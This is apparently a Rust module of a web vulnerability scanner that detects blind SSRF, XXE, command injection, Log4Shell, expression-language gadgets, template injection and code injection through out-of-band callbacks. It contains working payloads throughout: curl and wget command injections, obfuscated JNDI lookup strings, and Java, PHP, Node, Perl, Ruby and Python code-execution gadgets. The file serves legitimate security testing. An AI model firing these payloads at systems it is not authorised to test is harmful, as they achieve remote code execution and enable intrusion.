//! Blind / out-of-band checks.
//!
//! These probes cannot be confirmed from the response body. Each check mints
//! unique OAST payloads, injects them into every plausible sink, then waits
//! once for callbacks. Anything that arrives after the wait window is picked
//! up by the runner's late-correlation pass.
//!
//! All four checks are `CheckScope::Request`: they fan out over
//! `ctx.insertion_points`, and a single wait amortises the callback timeout
//! across every probe in the request.

use std::collections::HashMap;

use vane_core::active::{ActiveCheck, ActiveCheckContext};
use vane_core::http::HttpExchange;
use vane_core::issue::{Confidence, Finding};
use vane_core::oast::{OastPayload, OastSpec};
use vane_core::task::CheckScope;
use vane_core::{InsertionKind, InsertionPoint, Phase};

pub fn all_blind_checks() -> Vec<Box<dyn ActiveCheck>> {
    let mut checks: Vec<Box<dyn ActiveCheck>> = vec![
        Box::new(SsrfOast),
        Box::new(BlindXxe),
        Box::new(BlindCmdInjection),
        Box::new(Log4ShellJndi),
    ];
    checks.extend(gadget_checks());
    checks.extend(template_gadget_checks());
    checks.extend(code_injection_checks());
    checks
}

/// One injected probe: payload id, parameter name, and the request/response.
struct Probe {
    id: String,
    parameter: String,
    exchange: HttpExchange,
}

/// Parameter names and values that typically carry a URL / host the server
/// will fetch. Kept deliberately broad; the callback is what decides.
fn url_like(ip: &InsertionPoint) -> bool {
    const NAMES: &[&str] = &[
        "url",
        "uri",
        "link",
        "href",
        "src",
        "source",
        "dest",
        "destination",
        "redirect",
        "redirect_url",
        "redirect_uri",
        "return",
        "returnurl",
        "next",
        "target",
        "callback",
        "callback_url",
        "webhook",
        "feed",
        "proxy",
        "host",
        "site",
        "domain",
        "image",
        "img",
        "avatar",
        "file",
        "fetch",
        "u",
        "to",
        "page",
    ];
    let name = ip.name.to_ascii_lowercase();
    if NAMES
        .iter()
        .any(|n| name == *n || name.ends_with(&format!("_{n}")))
    {
        return true;
    }
    let value = String::from_utf8_lossy(&ip.base_value).to_ascii_lowercase();
    value.starts_with("http://") || value.starts_with("https://") || value.starts_with("//")
}

fn oast_spec(
    ctx: &ActiveCheckContext<'_>,
    issue_def_id: u32,
    parameter: &str,
    detail: String,
) -> OastSpec {
    OastSpec {
        issue_def_id,
        url: ctx.exchange.request.url.to_string(),
        parameter: Some(parameter.to_string()),
        detail,
    }
}

/// Wait once for any of the probes to fire, then build findings.
async fn correlate(
    ctx: &ActiveCheckContext<'_>,
    issue_def_id: u32,
    probes: Vec<Probe>,
    detail: &str,
) -> Vec<Finding> {
    let Some(oast) = ctx.oast else {
        return vec![];
    };
    if probes.is_empty() {
        return vec![];
    }
    let ids: Vec<String> = probes.iter().map(|p| p.id.clone()).collect();
    let hits = oast.wait_any(&ids, oast.timeout()).await;
    let by_id: HashMap<&str, &Probe> = probes.iter().map(|p| (p.id.as_str(), p)).collect();

    let mut findings = Vec::new();
    for (id, interactions) in hits {
        let Some(probe) = by_id.get(id.as_str()) else {
            continue;
        };
        let protocols: Vec<String> = interactions
            .iter()
            .map(|i| format!("{} {}", i.protocol, i.detail))
            .collect();
        let mut f = ctx.finding(
            issue_def_id,
            format!(
                "Parameter '{}' triggered an out-of-band callback ({}). {detail}",
                probe.parameter,
                protocols.join("; ")
            ),
            Confidence::Certain,
        );
        f.parameter = Some(probe.parameter.clone());
        f.evidence = vec![ctx.exchange.clone(), probe.exchange.clone()];
        f.oast = interactions;
        findings.push(f);
    }
    findings
}

// ------------------------------------------------------------------- SSRF

struct SsrfOast;

impl ActiveCheck for SsrfOast {
    fn id(&self) -> &'static str {
        "ssrf.oast"
    }
    fn phase(&self) -> Phase {
        Phase::A2
    }
    fn scope(&self) -> CheckScope {
        CheckScope::Request
    }
    fn issue_def_id(&self) -> u32 {
        3146256
    }
    fn uses_oast(&self) -> bool {
        true
    }

    fn run<'a>(
        &'a self,
        ctx: &'a ActiveCheckContext<'a>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Vec<Finding>> + Send + 'a>> {
        Box::pin(async move {
            let Some(oast) = ctx.oast else {
                return vec![];
            };
            let base = &ctx.exchange.request;
            let mut probes = Vec::new();

            for ip in ctx.insertion_points {
                if !url_like(ip) {
                    continue;
                }
                let payload = oast.mint(oast_spec(
                    ctx,
                    self.issue_def_id(),
                    &ip.name,
                    "The server fetched an attacker-supplied URL.".into(),
                ));
                let request =
                    ip.build_request(base, &crate::helpers::encode_splice(ip, &payload.url));
                let Ok(response) = ctx.http.send(request.clone()).await else {
                    continue;
                };
                probes.push(Probe {
                    id: payload.id,
                    parameter: ip.name.clone(),
                    exchange: HttpExchange::observed(request, response),
                });
            }

            correlate(
                ctx,
                self.issue_def_id(),
                probes,
                "The application performed a server-side request to the callback host.",
            )
            .await
        })
    }
}

// -------------------------------------------------------------------- XXE

struct BlindXxe;

/// Declarations that make a parser fetch `url`, as a general entity (`&vane;`)
/// and as a parameter entity: parsers are often configured to refuse only the
/// first kind. The general one is declared first because a parser that skips
/// parameter entities ignores the declarations after one.
fn external_entities(url: &str) -> String {
    format!("<!ENTITY vane SYSTEM \"{url}\"><!ENTITY % vaneparam SYSTEM \"{url}\"> %vaneparam;")
}

fn looks_like_xml(ctx: &ActiveCheckContext<'_>) -> bool {
    let req = &ctx.exchange.request;
    let content_type = req
        .header("content-type")
        .unwrap_or("")
        .to_ascii_lowercase();
    content_type.contains("xml")
        || String::from_utf8_lossy(req.body())
            .trim_start()
            .starts_with('<')
}

impl ActiveCheck for BlindXxe {
    fn id(&self) -> &'static str {
        "xxe.oast"
    }
    fn phase(&self) -> Phase {
        Phase::A2
    }
    fn scope(&self) -> CheckScope {
        CheckScope::Request
    }
    fn issue_def_id(&self) -> u32 {
        1049600
    }
    fn uses_oast(&self) -> bool {
        true
    }

    fn run<'a>(
        &'a self,
        ctx: &'a ActiveCheckContext<'a>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Vec<Finding>> + Send + 'a>> {
        Box::pin(async move {
            let Some(oast) = ctx.oast else {
                return vec![];
            };
            let base = &ctx.exchange.request;
            let mut probes = Vec::new();
            if !looks_like_xml(ctx) {
                // A form or JSON endpoint may accept XML as well.
                let payload = oast.mint(oast_spec(
                    ctx,
                    self.issue_def_id(),
                    "(body sent as XML)",
                    "The XML parser resolved an external entity.".into(),
                ));
                let dtd = format!("<!DOCTYPE root [{}]>", external_entities(&payload.url));
                let request =
                    crate::active_more::as_xml(base, ctx.insertion_points, &dtd, |_, _| {
                        "&vane;".to_string()
                    });
                let Some(request) = request else {
                    return vec![];
                };
                if let Ok(response) = ctx.http.send(request.clone()).await {
                    probes.push(Probe {
                        id: payload.id,
                        parameter: "(body sent as XML)".into(),
                        exchange: HttpExchange::observed(request, response),
                    });
                }
            }

            // One payload per whole-body insertion point. The entity is both
            // defined and referenced so a parser that resolves it must fetch.
            for ip in ctx
                .insertion_points
                .iter()
                .filter(|ip| ip.kind == InsertionKind::EntireBody && looks_like_xml(ctx))
            {
                let payload = oast.mint(oast_spec(
                    ctx,
                    self.issue_def_id(),
                    &ip.name,
                    "The XML parser resolved an external entity.".into(),
                ));
                let document = format!(
                    "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n\
                     <!DOCTYPE vane [{}]>\n\
                     <vane>&vane;</vane>",
                    external_entities(&payload.url)
                );
                let request = ip.build_request(base, document.as_bytes());
                let Ok(response) = ctx.http.send(request.clone()).await else {
                    continue;
                };
                probes.push(Probe {
                    id: payload.id,
                    parameter: ip.name.clone(),
                    exchange: HttpExchange::observed(request, response),
                });
            }

            correlate(
                ctx,
                self.issue_def_id(),
                probes,
                "An XML external entity caused the parser to fetch the callback URL.",
            )
            .await
        })
    }
}

// -------------------------------------------------------- command injection

struct BlindCmdInjection;

impl ActiveCheck for BlindCmdInjection {
    fn id(&self) -> &'static str {
        "cmdi.oast"
    }
    fn phase(&self) -> Phase {
        Phase::A3
    }
    fn scope(&self) -> CheckScope {
        CheckScope::Request
    }
    fn issue_def_id(&self) -> u32 {
        1048832
    }
    fn uses_oast(&self) -> bool {
        true
    }

    fn run<'a>(
        &'a self,
        ctx: &'a ActiveCheckContext<'a>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Vec<Finding>> + Send + 'a>> {
        Box::pin(async move {
            let Some(oast) = ctx.oast else {
                return vec![];
            };
            let base = &ctx.exchange.request;
            let mut probes = Vec::new();

            for ip in ctx.insertion_points {
                if matches!(
                    ip.kind,
                    InsertionKind::EntireBody | InsertionKind::UrlPathFilename
                ) {
                    continue;
                }
                let payload = oast.mint(oast_spec(
                    ctx,
                    self.issue_def_id(),
                    &ip.name,
                    "A shell metacharacter caused command execution.".into(),
                ));
                // Same canary in each syntax; one callback proves it.
                for value in [
                    format!(";curl {};", payload.url),
                    format!("|curl {}|", payload.url),
                    format!("`curl {};echo 1`", payload.url),
                ] {
                    let value = crate::helpers::keep_argument(ip, &value);
                    let request =
                        ip.build_request(base, &crate::helpers::encode_splice(ip, &value));
                    if let Ok(response) = ctx.http.send(request.clone()).await {
                        probes.push(Probe {
                            id: payload.id.clone(),
                            parameter: ip.name.clone(),
                            exchange: HttpExchange::observed(request, response),
                        });
                    }
                }
            }

            correlate(
                ctx,
                self.issue_def_id(),
                probes,
                "Injected shell metacharacters executed a curl callback.",
            )
            .await
        })
    }
}

// -------------------------------------------------------- Log4Shell / JNDI

struct Log4ShellJndi;

const JNDI_HEADERS: &[&str] = &["user-agent", "referer", "x-forwarded-for"];

/// Log4Shell-style JNDI lookup expressions. Every variant resolves the
/// callback domain through DNS if evaluated; the protocol prefix and lookup
/// obfuscation vary so filters that only lowercase or match a single syntax
/// do not hide evaluation.
fn jndi_templates(domain: &str) -> Vec<String> {
    vec![
        format!("${{jndi:ldap://{domain}/a}}"),
        format!("${{${{lower:j}}ndi:ldap://{domain}/a}}"),
        format!("${{jndi:rmi://{domain}/a}}"),
        format!("${{jndi:ldaps://{domain}/a}}"),
        format!("${{jndi:dns://{domain}/a}}"),
        format!("${{jndi:${{lower:l}}${{lower:d}}ap://{domain}/a}}"),
        format!("${{${{env:VANE:-j}}ndi:ldap://{domain}/a}}"),
    ]
}

impl ActiveCheck for Log4ShellJndi {
    fn id(&self) -> &'static str {
        "log4shell.jndi"
    }
    fn phase(&self) -> Phase {
        Phase::A3
    }
    fn scope(&self) -> CheckScope {
        CheckScope::Request
    }
    fn issue_def_id(&self) -> u32 {
        3146240
    }
    fn uses_oast(&self) -> bool {
        true
    }

    fn run<'a>(
        &'a self,
        ctx: &'a ActiveCheckContext<'a>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Vec<Finding>> + Send + 'a>> {
        Box::pin(async move {
            let Some(oast) = ctx.oast else {
                return vec![];
            };
            let base = &ctx.exchange.request;
            let mut probes: Vec<Probe> = Vec::new();

            // Header sinks first (where JNDI lookups classically land), then
            // every derived parameter.
            let candidates: Vec<&InsertionPoint> = ctx
                .insertion_points
                .iter()
                .filter(|ip| {
                    (ip.kind == InsertionKind::Header
                        && JNDI_HEADERS.iter().any(|h| ip.name.eq_ignore_ascii_case(h)))
                        || !matches!(
                            ip.kind,
                            InsertionKind::Header
                                | InsertionKind::EntireBody
                                | InsertionKind::UrlPathFilename
                        )
                })
                .collect();

            for ip in candidates {
                let payload: OastPayload = oast.mint(oast_spec(
                    ctx,
                    self.issue_def_id(),
                    &ip.name,
                    "A log message contained a JNDI lookup expression.".into(),
                ));
                for expression in jndi_templates(&payload.domain) {
                    let request =
                        ip.build_request(base, &crate::helpers::encode_splice(ip, &expression));
                    if let Ok(response) = ctx.http.send(request.clone()).await {
                        probes.push(Probe {
                            id: payload.id.clone(),
                            parameter: ip.name.clone(),
                            exchange: HttpExchange::observed(request, response),
                        });
                    }
                }
            }

            correlate(
                ctx,
                self.issue_def_id(),
                probes,
                "A JNDI lookup expression was evaluated, producing a DNS/HTTP callback.",
            )
            .await
        })
    }
}

// ------------------------------------------- OGNL / SpEL gadget chains
//
// Arithmetic evaluation (A2 `el.expression`) proves an expression language is
// interpreting input. These A3 checks go one step further: they inject
// well-known Java object-graph gadgets that resolve a callback hostname or
// make an HTTP request. A callback proves the evaluator reached Java classes
// (Runtime / InetAddress / URL / JNDI), i.e. exploitation beyond evaluation.

struct GadgetProbe {
    check_id: &'static str,
    issue_def_id: u32,
    family: &'static str,
    /// Templates with `{url}` (HTTP callback) and/or `{domain}` (DNS callback).
    templates: &'static [&'static str],
}

const OGNL_GADGET: GadgetProbe = GadgetProbe {
    check_id: "ognl.gadget",
    issue_def_id: 1052448,
    family: "OGNL",
    templates: &[
        "%{@java.net.InetAddress@getByName('{domain}')}",
        "%{@java.lang.Runtime@getRuntime().exec('curl {url}')}",
        "%{(#rt=@java.lang.Runtime@getRuntime()).(#rt.exec('curl {url}'))}",
        "${@java.net.InetAddress@getByName('{domain}')}",
    ],
};

const SPEL_GADGET: GadgetProbe = GadgetProbe {
    check_id: "spel.gadget",
    issue_def_id: 1052448,
    family: "SpEL",
    templates: &[
        "${T(java.net.InetAddress).getByName('{domain}')}",
        "${T(java.lang.Runtime).getRuntime().exec('curl {url}')}",
        "#{T(java.net.InetAddress).getByName('{domain}')}",
        "[[${T(java.lang.Runtime).getRuntime().exec('curl {url}')}]]",
        "${new java.net.URL('{url}').openConnection().getInputStream()}",
    ],
};

fn gadget_checks() -> Vec<Box<dyn ActiveCheck>> {
    vec![
        Box::new(GadgetCheck(&OGNL_GADGET)),
        Box::new(GadgetCheck(&SPEL_GADGET)),
    ]
}

struct GadgetCheck(&'static GadgetProbe);

impl ActiveCheck for GadgetCheck {
    fn id(&self) -> &str {
        self.0.check_id
    }
    fn phase(&self) -> Phase {
        Phase::A3
    }
    fn scope(&self) -> CheckScope {
        CheckScope::Request
    }
    fn issue_def_id(&self) -> u32 {
        self.0.issue_def_id
    }
    fn uses_oast(&self) -> bool {
        true
    }

    fn run<'a>(
        &'a self,
        ctx: &'a ActiveCheckContext<'a>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Vec<Finding>> + Send + 'a>> {
        Box::pin(async move {
            let Some(oast) = ctx.oast else {
                return vec![];
            };
            let base = &ctx.exchange.request;
            let mut probes = Vec::new();

            for ip in ctx.insertion_points {
                // Whole-body blobs and path segments are not expression
                // parameters; derived fields inside bodies are already points.
                if matches!(
                    ip.kind,
                    InsertionKind::EntireBody | InsertionKind::UrlPathFilename
                ) {
                    continue;
                }
                let payload = oast.mint(oast_spec(
                    ctx,
                    self.0.issue_def_id,
                    &ip.name,
                    format!(
                        "An injected {} expression evaluated a Java object-graph gadget.",
                        self.0.family
                    ),
                ));
                for template in self.0.templates {
                    let value = template
                        .replace("{url}", &payload.url)
                        .replace("{domain}", &payload.domain);
                    let value = crate::helpers::keep_argument(ip, &value);
                    let request =
                        ip.build_request(base, &crate::helpers::encode_splice(ip, &value));
                    if let Ok(response) = ctx.http.send(request.clone()).await {
                        probes.push(Probe {
                            id: payload.id.clone(),
                            parameter: ip.name.clone(),
                            exchange: HttpExchange::observed(request, response),
                        });
                    }
                }
            }

            correlate(
                ctx,
                self.0.issue_def_id,
                probes,
                &format!(
                    "An injected {} expression reached a Java gadget chain and made an outbound connection.",
                    self.0.family
                ),
            )
            .await
        })
    }
}

// ----------------------------------- SSTI / SSI template execution gadgets
//
// Arithmetic template evaluation is proven at A2 (`ssti.expression`). These
// A3 checks inject command-injection payloads for common template engines and
// SSI directives, using an OAST URL as the callback; execution is confirmed by
// an HTTP callback.

struct TemplateGadget {
    check_id: &'static str,
    issue_def_id: u32,
    family: &'static str,
    templates: &'static [&'static str],
}

const SSTI_OAST: TemplateGadget = TemplateGadget {
    check_id: "ssti.oast",
    issue_def_id: 1052800,
    family: "server-side template",
    templates: &[
        "<%= system('curl {url}') %>",
        "{{ cycler.__init__.__globals__.os.popen('curl {url}').read() }}",
        "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"curl {url}\")}",
        "#set($rt=$class.forName('java.lang.Runtime').getRuntime())#set($ex=$rt.exec('curl {url}'))$ex.waitFor()",
        "{{ ['curl {url}']|filter('system') }}",
        "${__import__('os').popen('curl {url}').read()}",
    ],
};

const SSI_OAST: TemplateGadget = TemplateGadget {
    check_id: "ssi.oast",
    issue_def_id: 9000312,
    family: "server-side includes",
    templates: &[
        "<!--#exec cmd=\"curl {url}\" -->",
        "<!--#exec cmd='curl {url}' -->",
        "<!--#exec cmd=\"wget -qO- {url}\" -->",
    ],
};

fn template_gadget_checks() -> Vec<Box<dyn ActiveCheck>> {
    vec![
        Box::new(TemplateGadgetCheck(&SSTI_OAST)),
        Box::new(TemplateGadgetCheck(&SSI_OAST)),
    ]
}

struct TemplateGadgetCheck(&'static TemplateGadget);

impl ActiveCheck for TemplateGadgetCheck {
    fn id(&self) -> &str {
        self.0.check_id
    }
    fn phase(&self) -> Phase {
        Phase::A3
    }
    fn scope(&self) -> CheckScope {
        CheckScope::Request
    }
    fn issue_def_id(&self) -> u32 {
        self.0.issue_def_id
    }
    fn uses_oast(&self) -> bool {
        true
    }

    fn run<'a>(
        &'a self,
        ctx: &'a ActiveCheckContext<'a>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Vec<Finding>> + Send + 'a>> {
        Box::pin(async move {
            let Some(oast) = ctx.oast else {
                return vec![];
            };
            let base = &ctx.exchange.request;
            let mut probes = Vec::new();
            for ip in ctx.insertion_points {
                if matches!(
                    ip.kind,
                    InsertionKind::EntireBody | InsertionKind::UrlPathFilename
                ) {
                    continue;
                }
                let payload = oast.mint(oast_spec(
                    ctx,
                    self.0.issue_def_id,
                    &ip.name,
                    format!(
                        "An injected {} expression executed a callback command.",
                        self.0.family
                    ),
                ));
                for template in self.0.templates {
                    let value = template.replace("{url}", &payload.url);
                    let value = crate::helpers::keep_argument(ip, &value);
                    let request =
                        ip.build_request(base, &crate::helpers::encode_splice(ip, &value));
                    if let Ok(response) = ctx.http.send(request.clone()).await {
                        probes.push(Probe {
                            id: payload.id.clone(),
                            parameter: ip.name.clone(),
                            exchange: HttpExchange::observed(request, response),
                        });
                    }
                }
            }
            correlate(
                ctx,
                self.0.issue_def_id,
                probes,
                &format!(
                    "An injected {} expression executed a callback command.",
                    self.0.family
                ),
            )
            .await
        })
    }
}

// ------------------------------------------------- language code injection
//
// One table entry per language runtime. Each check mints a single callback
// per insertion point and sends every syntax template with it; any callback
// proves the injected expression was executed as code. Phase A3: these are
// intrusive probes and only run on that tier.

struct CodeInjection {
    check_id: &'static str,
    issue_def_id: u32,
    language: &'static str,
    templates: &'static [&'static str],
}

const PHP_CODE_INJECTION: CodeInjection = CodeInjection {
    check_id: "codeinjection.php",
    issue_def_id: 1051648,
    language: "PHP",
    templates: &[
        "<?php system('curl {url}'); ?>",
        "<?php echo shell_exec('curl {url}'); ?>",
        "<?php $vane=file_get_contents('{url}'); ?>",
        "system('curl {url}')",
        "system('curl {url}');",
        // Works on servers without curl, and in no other language.
        "file_get_contents('{url}');",
    ],
};

const SSJI_CODE_INJECTION: CodeInjection = CodeInjection {
    check_id: "codeinjection.node",
    issue_def_id: 1051904,
    language: "server-side JavaScript",
    templates: &[
        "require('child_process').exec('curl {url}')",
        "process.mainModule.require('child_process').execSync('curl {url}')",
        "this.constructor.constructor('return process')().mainModule.require('child_process').execSync('curl {url}')",
    ],
};

const PERL_CODE_INJECTION: CodeInjection = CodeInjection {
    check_id: "codeinjection.perl",
    issue_def_id: 1052160,
    language: "Perl",
    templates: &[
        "open(my $vane, '-|', 'curl {url}');",
        "qx{{url}}",
        // `system('...');` would be valid PHP as well.
        "system(qw(curl {url}));",
    ],
};

const RUBY_CODE_INJECTION: CodeInjection = CodeInjection {
    check_id: "codeinjection.ruby",
    issue_def_id: 1052416,
    language: "Ruby",
    // No backticks: a shell runs those too, see `cmdi.oast`.
    templates: &["%x(curl {url})", "system('curl {url}')"],
};

const PYTHON_CODE_INJECTION: CodeInjection = CodeInjection {
    check_id: "codeinjection.python",
    issue_def_id: 1052432,
    language: "Python",
    templates: &[
        "__import__('os').system('curl {url}')",
        "eval(\"__import__('os').system('curl {url}')\")",
        "__import__('os').popen('curl {url}').read()",
    ],
};

fn code_injection_checks() -> Vec<Box<dyn ActiveCheck>> {
    vec![
        Box::new(PHP_CODE_INJECTION),
        Box::new(SSJI_CODE_INJECTION),
        Box::new(PERL_CODE_INJECTION),
        Box::new(RUBY_CODE_INJECTION),
        Box::new(PYTHON_CODE_INJECTION),
    ]
}

impl ActiveCheck for CodeInjection {
    fn id(&self) -> &'static str {
        self.check_id
    }
    fn phase(&self) -> Phase {
        Phase::A3
    }
    fn scope(&self) -> CheckScope {
        CheckScope::Request
    }
    fn issue_def_id(&self) -> u32 {
        self.issue_def_id
    }
    fn uses_oast(&self) -> bool {
        true
    }

    fn run<'a>(
        &'a self,
        ctx: &'a ActiveCheckContext<'a>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Vec<Finding>> + Send + 'a>> {
        Box::pin(async move {
            let Some(oast) = ctx.oast else {
                return vec![];
            };
            let base = &ctx.exchange.request;
            let mut probes = Vec::new();

            for ip in ctx.insertion_points {
                // A code fragment cannot be a path segment; skip it so raw
                // spaces and quotes never reach the request line.
                if ip.kind == InsertionKind::UrlPathFilename {
                    continue;
                }
                let payload = oast.mint(oast_spec(
                    ctx,
                    self.issue_def_id,
                    &ip.name,
                    format!(
                        "Injected {} was executed as code by the server.",
                        self.language
                    ),
                ));
                for template in self.templates {
                    let value = template.replace("{url}", &payload.url);
                    let value = crate::helpers::keep_argument(ip, &value);
                    let request =
                        ip.build_request(base, &crate::helpers::encode_splice(ip, &value));
                    if let Ok(response) = ctx.http.send(request.clone()).await {
                        probes.push(Probe {
                            id: payload.id.clone(),
                            parameter: ip.name.clone(),
                            exchange: HttpExchange::observed(request, response),
                        });
                    }
                }
            }

            correlate(
                ctx,
                self.issue_def_id,
                probes,
                &format!(
                    "An injected {} expression executed a callback command.",
                    self.language
                ),
            )
            .await
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use bytes::Bytes;

    fn ip(name: &str, value: &str) -> InsertionPoint {
        InsertionPoint::splice(
            InsertionKind::ParamUrl,
            name,
            value.as_bytes().to_vec(),
            0..0,
        )
    }

    #[test]
    fn url_heuristics() {
        assert!(url_like(&ip("url", "x")));
        assert!(url_like(&ip("redirect_url", "x")));
        assert!(url_like(&ip("anything", "http://x")));
        assert!(!url_like(&ip("name", "ada")));
    }

    #[test]
    fn json_payloads_are_quoted() {
        let json_ip =
            InsertionPoint::splice(InsertionKind::ParamJson, "url", b"\"x\"".to_vec(), 0..0);
        assert_eq!(
            crate::helpers::encode_splice(&json_ip, "a\"b"),
            b"\"a\\\"b\"".to_vec()
        );
        assert_eq!(
            crate::helpers::encode_splice(&ip("url", "x"), "plain"),
            b"plain".to_vec()
        );
    }

    #[test]
    fn template_gadget_checks_cover_ssti_and_ssi() {
        let checks = template_gadget_checks();
        assert_eq!(checks.len(), 2);
        assert_eq!(checks[0].id(), "ssti.oast");
        assert_eq!(checks[0].issue_def_id(), 1052800);
        assert_eq!(checks[1].id(), "ssi.oast");
        assert_eq!(checks[1].issue_def_id(), 9000312);
        for check in &checks {
            assert_eq!(check.phase(), Phase::A3);
            assert_eq!(check.scope(), CheckScope::Request);
            assert!(check.uses_oast());
        }
        assert!(SSTI_OAST.templates.iter().all(|t| t.contains("{url}")));
        assert!(SSI_OAST.templates.iter().all(|t| t.contains("{url}")));
        assert!(SSI_OAST.templates.iter().any(|t| t.contains("<!--#exec")));
    }

    #[test]
    fn gadget_checks_cover_ognl_and_spel_templates() {
        let checks = gadget_checks();
        assert_eq!(checks.len(), 2);
        let ids: Vec<&str> = checks.iter().map(|c| c.id()).collect();
        assert_eq!(ids, ["ognl.gadget", "spel.gadget"]);
        for check in &checks {
            assert_eq!(check.phase(), Phase::A3);
            assert_eq!(check.scope(), CheckScope::Request);
            assert!(check.uses_oast());
            assert_eq!(check.issue_def_id(), 1052448);
        }
        for gadget in [&OGNL_GADGET, &SPEL_GADGET] {
            assert!(
                gadget
                    .templates
                    .iter()
                    .all(|t| t.contains("{url}") || t.contains("{domain}")),
                "{}: every template must carry a callback address",
                gadget.check_id
            );
            assert!(gadget.templates.iter().any(|t| t.contains("InetAddress")));
            assert!(gadget.templates.iter().any(|t| t.contains("Runtime")));
        }
        assert!(SPEL_GADGET.templates.iter().any(|t| t.contains("T(java.")));
        assert!(OGNL_GADGET.templates.iter().any(|t| t.starts_with("%{")));
    }

    #[test]
    fn jndi_templates_cover_schemes_and_obfuscations() {
        let domain = "deadbeef0001.oast.vane.test";
        let templates = jndi_templates(domain);
        assert!(templates.len() >= 5);
        for prefix in [
            "${jndi:ldap://",
            "${${lower:j}ndi:ldap://",
            "${jndi:rmi://",
            "${jndi:ldaps://",
            "${jndi:dns://",
            "${jndi:${lower:l}${lower:d}ap://",
            "${${env:VANE:-j}ndi:ldap://",
        ] {
            assert!(
                templates.iter().any(|t| t.starts_with(prefix)),
                "missing JNDI template prefix {prefix}"
            );
        }
        assert!(templates.iter().all(|t| t.contains(domain)));
    }

    #[test]
    fn code_injection_table_is_complete() {
        let checks = code_injection_checks();
        assert_eq!(checks.len(), 5);
        let mut ids = std::collections::HashSet::new();
        for check in &checks {
            assert!(
                ids.insert(check.id().to_string()),
                "duplicate check id {}",
                check.id()
            );
            assert_eq!(check.phase(), Phase::A3);
            assert!(check.uses_oast());
            assert!(!check.issue_def_id().to_string().is_empty());
        }
        for engine in [
            &PHP_CODE_INJECTION,
            &SSJI_CODE_INJECTION,
            &PERL_CODE_INJECTION,
            &RUBY_CODE_INJECTION,
            &PYTHON_CODE_INJECTION,
        ] {
            assert!(
                engine.templates.iter().all(|t| t.contains("{url}")),
                "{}: every template must carry the callback URL",
                engine.check_id
            );
        }
    }

    #[test]
    fn xml_detection_reads_content_type_and_body() {
        use vane_core::http::{HttpExchange, Request, Response, ResponseMeta};
        let url: url::Url = "http://t.test/x".parse().unwrap();
        let req = Request::from_raw(
            url.clone(),
            Bytes::from_static(
                b"POST /x HTTP/1.1\r\nHost: t.test\r\nContent-Type: application/xml\r\n\r\n<a/>",
            ),
        );
        let resp = Response::from_raw(
            Bytes::from_static(b"HTTP/1.1 200 OK\r\n\r\n"),
            ResponseMeta::unmeasured(),
        );
        let exchange = HttpExchange::observed(req, resp);
        struct NoHttp;
        impl vane_core::active::AuditHttp for NoHttp {
            fn send<'b>(
                &'b self,
                _request: Request,
            ) -> std::pin::Pin<
                Box<dyn std::future::Future<Output = anyhow::Result<Response>> + Send + 'b>,
            > {
                Box::pin(async { anyhow::bail!("unused") })
            }
        }
        let catalog = crate::catalog::TomlCatalog::embedded();
        let ctx = ActiveCheckContext {
            exchange: &exchange,
            insertion_point: None,
            insertion_points: &[],
            catalog: &catalog,
            http: &NoHttp,
            oast: None,
            stored: None,
        };
        assert!(looks_like_xml(&ctx));
    }
}
